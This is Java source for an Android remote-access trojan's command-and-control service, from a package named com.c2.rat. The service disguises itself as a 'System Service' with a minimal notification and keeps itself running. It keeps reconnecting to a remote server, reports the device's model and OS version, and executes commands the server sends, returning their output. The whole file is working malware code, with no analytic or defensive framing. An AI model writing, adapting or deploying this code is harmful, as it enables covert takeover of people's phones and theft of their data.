package com.c2.rat;
import android.app.*; import android.content.Intent; import android.os.Build; import android.os.IBinder;
import io.socket.client.IO; import io.socket.client.Socket;
import org.json.JSONObject;
import java.net.URI;

public class C2Service extends Service {
    private Socket socket;

    @Override public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel("c2","System",NotificationManager.IMPORTANCE_MIN);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
            startForeground(1, new Notification.Builder(this,"c2").setContentTitle("System Service").setSmallIcon(android.R.drawable.ic_menu_manage).build());
        }
        connect();
    }

    private void connect() {
        try {
            IO.Options opts = new IO.Options();
            opts.reconnection = true;
            opts.reconnectionAttempts = Integer.MAX_VALUE;
            opts.reconnectionDelay = 2000;
            opts.reconnectionDelayMax = 10000;
            opts.timeout = 20000;
            socket = IO.socket(URI.create(Config.SERVER_URL), opts);

            socket.on(Socket.EVENT_CONNECT, a -> {
                try {
                    JSONObject d = new JSONObject();
                    d.put("password", Config.DEVICE_PASSWORD);
                    d.put("model", Build.MODEL);
                    d.put("version", Build.VERSION.RELEASE);
                    socket.emit("register_device", d);
                } catch (Exception e) { e.printStackTrace(); }
            });

            socket.on(Socket.EVENT_DISCONNECT, a -> {
                // Socket.IO will auto-reconnect
            });

            socket.on("run_cmd", a -> {
                try {
                    JSONObject data = (JSONObject) a[0];
                    String cmd = data.getString("command");
                    String args = data.optString("args", "");
                    String result = CommandHandler.execute(this, cmd, args);
                    JSONObject out = new JSONObject();
                    out.put("output", result);
                    socket.emit("cmd_result", out);
                } catch (Exception e) { e.printStackTrace(); }
            });

            socket.connect();
        } catch (Exception e) { e.printStackTrace(); }
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        if (socket != null && !socket.connected()) connect();
        return START_STICKY;
    }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() { if(socket != null) socket.disconnect(); super.onDestroy(); }
}
